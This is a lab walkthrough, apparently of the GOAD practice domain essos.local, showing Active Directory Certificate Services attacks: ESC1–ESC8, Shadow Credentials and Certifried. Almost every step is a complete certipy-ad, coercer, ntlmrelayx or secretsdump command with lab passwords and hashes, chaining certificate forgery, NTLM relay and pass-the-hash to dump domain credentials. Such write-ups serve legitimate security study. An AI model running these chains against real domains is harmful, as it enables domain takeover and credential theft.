# AD Certificate Services

Enumerate all vulnerable certificate templates on `essos.local` with `certipy-ad`:

```shell
certipy-ad find -dc-ip 10.1.0.12 -u khal.drogo@essos.local -p horse -json -vulnerable
```

## ESC1

The template `ESC1` is found to be vulnerable to **ESC1** abuse.

![esoss-esc1-vuln-cert](../../images/ad/goad/esoss-esc1-vuln-cert.png)

Request a certificate specifying `Administrator` as altname:

```shell
certipy-ad req -u khal.drogo -p horse -ca ESSOS-CA -target braavos.essos.local -template ESC1 -upn administrator@essos.local
```

![essos-esc1-req](../../images/ad/goad/essos-esc1-req.png)

Obtain TGT and NTLM hash for `Administrator` using the certificate:

```shell
certipy-ad auth -pfx administrator.pfx -dc-ip 10.1.0.12
```

![essos-esc1-auth](../../images/ad/goad/essos-esc1-auth.png)

Dump secrets passing the obtained hash on `braavos.essos.local`:

```shell
impacket-secretsdump -hashes aad3b435b51404eeaad3b435b51404ee:b1794c0bfede743de3a1c22425c2c5e1 essos.local/administrator@braavos.essos.local
```

![essos-esc1-pth-braavos](../../images/ad/goad/essos-esc1-pth-braavos.png)

`sql_svc` password is leaked: `YouWillNotKerboroast1ngMeeeeee`.

Dump secrets passing the obtained hash on `meereen.essos.local`:

```shell
impacket-secretsdump -hashes aad3b435b51404eeaad3b435b51404ee:b1794c0bfede743de3a1c22425c2c5e1 administrator@essos.local
```

![essos-esc1-pth-meeren](../../images/ad/goad/essos-esc1-pth-meeren.png)
## ESC2 + ESC3

Templates `ESC3-CRA` and `ESC3` are found to be vulnerable to **ESC3** abuse.

![esoss-esc3-vuln-cert](../../images/ad/goad/esoss-esc3-vuln-cert.png)

![esoss-esc3-vuln-cert2](../../images/ad/goad/esoss-esc3-vuln-cert2.png)

Request a certificate to the enrolling agent:

```shell
certipy-ad req -username khal.drogo -password horse -ca ESSOS-CA -target braavos.essos.local -template ESC3-CRA
```

![esoss-esc3-req1](../../images/ad/goad/esoss-esc3-req1.png)

Request a certificate on behalf of `Administrator` using the enrolling agent provided certificate:

```shell
certipy-ad req -username khal.drogo -password horse -ca ESSOS-CA -target braavos.essos.local -template ESC3 -on-behalf-of 'essos\Administrator' -pfx khal.drogo.pfx
```

![esoss-esc3-req2](../../images/ad/goad/esoss-esc3-req2.png)

Authenticate as `Administrator` to the DC:

```shell
certipy-ad auth -pfx administrator.pfx -dc-ip 10.1.0.12
```

![esoss-esc3-auth](../../images/ad/goad/esoss-esc3-auth.png)

Template `ESC2` is also suitable for **ESC3** abuse since has the **Enrollment Agent** setting set to true.

![esoss-esc2-vuln-cert](../../images/ad/goad/esoss-esc2-vuln-cert.png)

## ESC4

The template `ESC4` is found to be vulnerable to **ESC4** abuse.

![esoss-esc4-vuln-cert](../../images/ad/goad/esoss-esc4-vuln-cert.png)

Abuse `khal.drogo` overly permissive rights on the certificate template making it vulnerable to **ESC1**:

```shell
certipy-ad template -dc-ip 10.1.0.12 -username khal.drogo -password horse -template ESC4 -save-old
```

![esoss-esc4-edit-template](../../images/ad/goad/esoss-esc4-edit-template.png)

Recheck the template:

```shell
certipy-ad find -dc-ip 10.1.0.12 -u khal.drogo@essos.local -p horse -stdout -vulnerable
```

![esoss-esc4-result](../../images/ad/goad/esoss-esc4-result.png)

Restore the template to its original configuration:

```shell
certipy-ad template -dc-ip 10.1.0.12  -username khal.drogo -password horse -template ESC4 -configuration ESC4.json
```

![esoss-esc4-restore-template](../../images/ad/goad/esoss-esc4-restore-template.png)

## ESC6

`ESSOS-CA` seems to be vulnerable to **ESC6**.

![esoss-esc6-vuln-ca](../../images/ad/goad/esoss-esc6-vuln-ca.png)

Even though the flag `EDITF_ATTRIBUTESUBJECTALTNAME2` appears to be set, the server seems to be patched agaist this attack.


## ESC8

`ESSOS-CA` seems to be vulnerable to **ESC8**.

![esoss-esc8-vuln-ca](../../images/ad/goad/esoss-esc8-vuln-ca.png)

Force `MEEREEN.essos.local` to authenticate against the attacker machine:

```shell
coercer coerce -u khal.drogo -d essos.local -p horse -t essos.local -l 10.1.0.4
```

Relay received credentials to the AD CS server to request a new certificate with template `DomainController`:

```shell
certipy-ad relay -target 'http://braavos.essos.local' -template DomainController
```

![esoss-esc8-coerce-ntlm-relay](../../images/ad/goad/esoss-esc8-coerce-ntlm-relay.png)

Pass the obtained hashes attack to dump credentials:
```shell
impacket-secretsdump -hashes aad3b435b51404eeaad3b435b51404ee:2ed16485d41a887f04791d626e77efef 'ESSOS/MEEREEN$'@essos.local
```

![esoss-esc8-pth](../../images/ad/goad/esoss-esc8-pth.png)

The same result can be achieved with Impacket's `ntlmrelayx`:

```shell
impacket-ntlmrelayx -t 'http://braavos.essos.local/certsrv/certfnsh.asp' --adcs --template DomainController -l dumps
```

![esoss-esc8-ntlmrelayx](../../images/ad/goad/esoss-esc8-ntlmrelayx.png)

## Shadow Credentials

#### User Account

`khal.drogo` has `GenericAll` rights on `viserys.targaryen`:

![essos-shadow-credential-enum](../../images/ad/goad/essos-shadow-credential-enum.png)

Perform a Shadow Credential attack abusing these privileges:

```shell
certipy-ad shadow auto -username khal.drogo@essos.local -p horse -account viserys.targaryen
```


![essos-shadow-credential-exploit](../../images/ad/goad/essos-shadow-credential-exploit.png)

Use obtained ticket to perform some other operations:

```shell
export KRB5CCNAME=viserys.targaryen.ccache
impacket-GetADUsers -k -no-pass essos.local/viserys.targaryen -all
```

![essos-shadow-credential-ptt](../../images/ad/goad/essos-shadow-credential-ptt.png)

#### Computer Account

Since a computer object can set the `msDS-KeyCredentialLink` for itself if it's not already set, perform a Shadow Credential relay attack:

```shell
coercer coerce -u khal.drogo -d essos.local -p horse -t braavos.essos.local -l 10.1.0.4
```

```shell
impacket-ntlmrelayx -t ldaps://meereen.essos.local --shadow-credentials --shadow-target 'BRAAVOS$' --remove-mic -smb2support --no-validate-privs
```

![essos-shadow-credential-relay](../../images/ad/goad/essos-shadow-credential-relay.png)

Note that, since DC is a Windows Server 2016, it's vulnerable to **CVE-2019-1019** (drop-the-mic); this allows to relay credentials from SMB to LDAP.

Decrypt the output pfx in order to use it with `certipy-ad` to authenticate to the DC:

```shell
certipy-ad cert -pfx i5XJWpcU.pfx -password "r4gPME65qEZuiiLomZya" -export -out 'BRAAVOS$.pfx'
certipy-ad auth -pfx BRAAVOS\$.pfx -dc-ip 10.1.0.12 -u 'BRAAVOS$' -domain essos.local
```

![essos-shadow-credential-relay-auth](../../images/ad/goad/essos-shadow-credential-relay-auth.png)

## Certifried

Being the AD CS server a Windows 2019, it could be vulnerable to CVE-2022–26923.

Add a machine account with a spoofed `dNSHostName` with `certipy-ad`:

```shell
certipy-ad account create -u khal.drogo@essos.local -p horse -user 'certifried$' -dns 'meereen.essos.local' -dc-ip 10.1.0.12
```

![essos-certifried-create-account](../../images/ad/goad/essos-certifried-create-account.png)

Request a certificate for the created machine account:

```shell
certipy-ad req -u 'certifried$'@essos.local -p 'lityYSptCNMMfzGn' -ca ESSOS-CA -template Machine -target braavos.essos.local -debug
```

![essos-certifried-req-certificate](../../images/ad/goad/essos-certifried-req-certificate.png)

Authenticate with the certificate:

```shell
certipy-ad auth -pfx meereen.pfx -dc-ip 10.1.0.12
```

![essos-certifried-create-account](../../images/ad/goad/essos-certifried-create-account.png)

Pass the hash with Impacket's `secretsdump`:

```shell
impacket-secretsdump -hashes aad3b435b51404eeaad3b435b51404ee:2ed16485d41a887f04791d626e77efef 'ESSOS.local/MEEREEN$'@meereen.essos.local
```

![essos-certifried-pth](../../images/ad/goad/essos-certifried-pth.png)

